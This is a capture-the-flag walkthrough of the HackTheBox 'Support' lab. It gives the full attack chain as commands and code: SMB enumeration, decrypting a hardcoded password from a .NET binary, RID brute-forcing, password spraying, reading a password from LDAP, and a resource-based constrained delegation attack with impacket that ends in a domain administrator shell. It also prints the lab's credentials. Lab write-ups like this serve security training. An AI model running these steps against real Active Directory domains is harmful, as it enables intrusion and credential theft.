# -HTB-Support

<img width="1308" height="135" alt="image" src="https://github.com/user-attachments/assets/2b566dfa-3a23-457f-bbf0-61e842162cc8" />


# Reconnaissance & Enumeration

### We initiate the reconnaissance phase with a comprehensive Nmap scan to identify open ports and running services

```bash
nmap -p- -sVC -o nmap_scan -vv --min-rate=5000 10.129.3.12 
```

<img width="929" height="743" alt="image" src="https://github.com/user-attachments/assets/581f5793-95c2-47ad-bcbb-61ffff94592d" />

## Next, we check for anonymous SMB access using NetExec with the Guest account. The scan confirms that anonymous access is allowed

```bash
nxc smb 10.129.3.12 -u 'Guest' -p '' 
```

<img width="945" height="120" alt="image" src="https://github.com/user-attachments/assets/284bae00-f238-4829-83cb-35fe30edee1d" />

# Enumerating the available SMB shares reveals a non-default share named "support-tools".

```bash
nxc smb 10.129.3.12 -u 'Guest' -p '' --shares
```

## Connecting to this share using smbclient, we discover an interesting archive "UserInfo.exe.zip" . We download it to our local machine for further analysis.

```bash
smbclient //10.129.3.12/support-tools -N 
```

<img width="675" height="243" alt="image" src="https://github.com/user-attachments/assets/3a722788-e8da-422d-8a70-ada715e5e4d8" />

<img width="859" height="205" alt="image" src="https://github.com/user-attachments/assets/48c6fb80-336a-48c5-9eae-c8b8c2658450" />

# Reverse Engineering & Credential Extraction

### We extract the archive and decompile the .NET binary UserInfo.exe into a local directory using ilspycmd . To quickly identify hardcoded secrets, we use grep to search for sensitive keywords.
   
```bash
ilspycmd UserInfo.exe -o ./decomp 
```


```bash
grep -riE "password|key|iv|decrypt|secret" ./decomp
```

<img width="1882" height="313" alt="image" src="https://github.com/user-attachments/assets/ba55c741-128e-4836-9eda-161990e8c3fd" />

enc_password = 0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E
key = armando
final xor = 0xDF

# We write a quick Python script to replicate the decryption routine and retrieve the plaintext password.  

```py
import base64

enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"
key = b"armando"
ciphertext = base64.b64decode(enc_password)

decrypted = ""
for i in range(len(ciphertext)):

#Replicating
    char = (ciphertext[i] ^ key[i % len(key)]) ^ 0xDF
    decrypted += chr(char)

print(f"{decrypted}")
```

<img width="366" height="41" alt="image" src="https://github.com/user-attachments/assets/e47034f0-82d0-4a32-9c2c-f4eb95615cc7" />

Extracted Password: nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz

# Active Directory Enumeration & Foothold

### To find out which account this password belongs to, we perform RID brute-forcing via SMB to dump a list of all domain users.

```bash
nxc smb 10.129.3.12 -u 'Guest' -p '' --rid-brute 
```

```
Administrator
Guest
krbtgt
DC$
ldap
support
smith.rosario
hernandez.stanley
wilson.shelby
anderson.damian
thomas.raphael
levine.leopoldo
raven.clifton
bardot.mary
cromwell.gerard
monroe.david
west.laura
langley.lucy
daughtler.mabel
stoll.rachelle
ford.victoria
```

### Using the generated user list we run a password spraying attack and successfully validate the password against the ldap service account


<img width="1344" height="400" alt="image" src="https://github.com/user-attachments/assets/1675d088-0814-4dff-afeb-ddd793651515" />

### With valid LDAP credentials, we query the Domain Controller for additional information, specifically targeting the support user's attributes (info, description, comment).


```bash
ldapsearch -x -H ldap://support.htb -D 'ldap@support.htb' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" "(sAMAccountName=support)" info description comment
```

<img width="1459" height="527" alt="image" src="https://github.com/user-attachments/assets/2d476c60-2743-4c26-8a58-b9d583ece7b9" />


### The query returns a plaintext password inside the info attribute: Ironside47pleasure40Watchful. We test this new set of credentials via SMB and confirm they are valid for the support user.


<img width="1277" height="82" alt="image" src="https://github.com/user-attachments/assets/65a74bb1-7e5f-40d4-a0d7-ae66eb0ff615" />

### We can now establish a remote session via Evil-Winrm and collect the user flag

<img width="1817" height="99" alt="image" src="https://github.com/user-attachments/assets/525d1cc1-92f7-4850-9696-5cab662e447c" />


```bash
evil-winrm -i support.htb -u "support" -p 'Ironside47pleasure40Watchful'
```

<img width="688" height="244" alt="image" src="https://github.com/user-attachments/assets/661be41d-db58-4fc9-abbe-4f5faae27130" />


# Privilege Escalation (RBCD Attack)

### Checking our privileges with whoami /all, we notice our user is part of the "Shared Support Accounts" group . To visualize the domain structure and find an attack path, we upload and execute SharpHound.exe.

<img width="1516" height="710" alt="image" src="https://github.com/user-attachments/assets/cfa1b504-3fe5-43bd-b11f-29cbfa33aa29" />

```PowerShell
upload SharpHound.exe
.\SharpHound.exe -c All
download 20260223081404_BloodHound.zip
```

<img width="978" height="339" alt="image" src="https://github.com/user-attachments/assets/22c81783-df6d-4578-8a5c-3931f6445243" />

### Importing the data into BloodHound reveals a critical misconfiguration: our group (Shared Support Accounts) has GenericAll rights over the Domain Controller object (DC$).

<img width="1270" height="186" alt="image" src="https://github.com/user-attachments/assets/ae4637ee-5d38-4e12-aba8-95fa49878c8f" />


### This setup—having both GenericAll over the DC and SeMachineAccountPrivilege—is the perfect scenario for a Resource-Based Constrained Delegation (RBCD) attack.

## Step 1: Create a Fake Computer Object
#### We use impacket-addcomputer to create a new machine account (seby$) that we control.

```bash
impacket-addcomputer 'support.htb/support:Ironside47pleasure40Watchful' -computer-name 'seby' -computer-pass 'Password123@' -dc-ip 10.129.3.12
```

## Step 2: Configure the Delegation
#### We abuse our GenericAll permissions to write to the msDS-AllowedToActOnBehalfOfOtherIdentity attribute of the DC, allowing our new computer to delegate credentials.

```bash
impacket-rbcd -action write -delegate-from 'seby$' -delegate-to 'DC$' -dc-ip 10.129.3.12 'support.htb/support:Ironside47pleasure40Watchful'
```

## Step 3: Impersonate the Administrator
#### We request a Service Ticket (ST) on behalf of the Administrator. To avoid Kerberos Clock Skew errors, we synchronize our request with the DC's time using faketime and ntpdate.


```bash
faketime "$(ntpdate -q 10.129.3.12 | cut -d ' ' -f 1,2)" impacket-getST -spn 'CIFS/dc.support.htb' -impersonate 'Administrator' 'support.htb/seby$:Password123@' -dc-ip 10.129.3.12
```

## Step 4: Obtain the Root Shell
#### Finally, we export the generated Kerberos ticket (.ccache) into our environment variables and use impacket-psexec (or wmiexec/smbexec) to authenticate directly as the Domain Admin and grab the root flag.

```bash
export KRB5CCNAME=Administrator@CIFS_dc.support.htb@SUPPORT.HTB.ccache
```

```bash
faketime "$(ntpdate -q 10.129.3.12 | cut -d ' ' -f 1,2)" impacket-psexec -k -no-pass dc.support.htb
```

<img width="1046" height="837" alt="image" src="https://github.com/user-attachments/assets/13f9ca23-0ada-4d79-8ec8-e398f905d991" />

